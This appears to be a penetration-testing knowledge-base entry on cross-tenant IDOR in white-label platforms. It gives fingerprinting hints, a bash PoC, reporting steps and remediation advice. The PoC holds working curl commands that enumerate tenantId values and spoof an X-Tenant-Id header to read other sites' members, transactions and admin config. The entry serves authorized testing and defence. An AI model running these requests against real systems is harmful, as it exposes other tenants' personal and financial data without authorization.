---
title: White-Label Multi-Tenant IDOR (tenantId/siteId Enumeration, Cross-Tenant Access Across Dozens of Sites)
cve: None (business logic)
severity: critical
cvss: 9.2
product: White-label/turnkey system (single backend hosting multiple sites)
versions: Any
ports: 80, 443
keywords: multi-tenant, tenant, siteId, white-label, turnkey, IDOR
entry: tenantId / siteId / merchantId in request body or headers
verified: false
sources: Compiled from public sources (business logic class, no CVE)
---

## Fingerprinting

- `siteId`, `tenantId`, `merchantId`, `brandId` appear in the login page or API responses;
- A single backend can switch between multiple domains (white-label).

## Prerequisites

- A regular account on any site; ability to capture a request containing tenant fields.

## PoC

```bash
# 1) Confirm your own tenant id
curl -s https://a.target.com/api/user/info -H "Authorization: Bearer <t>" | jq '.data.siteId,.data.tenantId'

# 2) Switch tenant to read other sites' data
for sid in 1 2 3 10 100; do
  echo "== tenant $sid"
  curl -s "https://a.target.com/api/report/member?tenantId=$sid&page=1&size=5" \
    -H "Authorization: Bearer <t>" | head -c 200; echo
done
# Verdict: returning other sites' members/transactions = hit

# 3) Bypass via X-Tenant header (some systems only trust the header)
curl -s https://a.target.com/api/admin/config -H "Authorization: Bearer <t>" -H "X-Tenant-Id: 2"
```

## Exploitation Steps

1. First read your own tenant fields (baseline);
2. Switch ids to read reports/members (read-only);
3. On a hit, "one turnkey operator with dozens of sites fully exposed" — state the number of sites in the report;
4. Evidence: diff between two responses with different tenantId values (redacted).

## Remediation and Mitigation

- Derive tenant id from the token; forbid passing it in the request body/headers; apply tenant filtering to all queries;
- Log and alert on cross-tenant access.

## References

- OWASP API1 BOLA; multi-tenant isolation flaw (CWE-639).
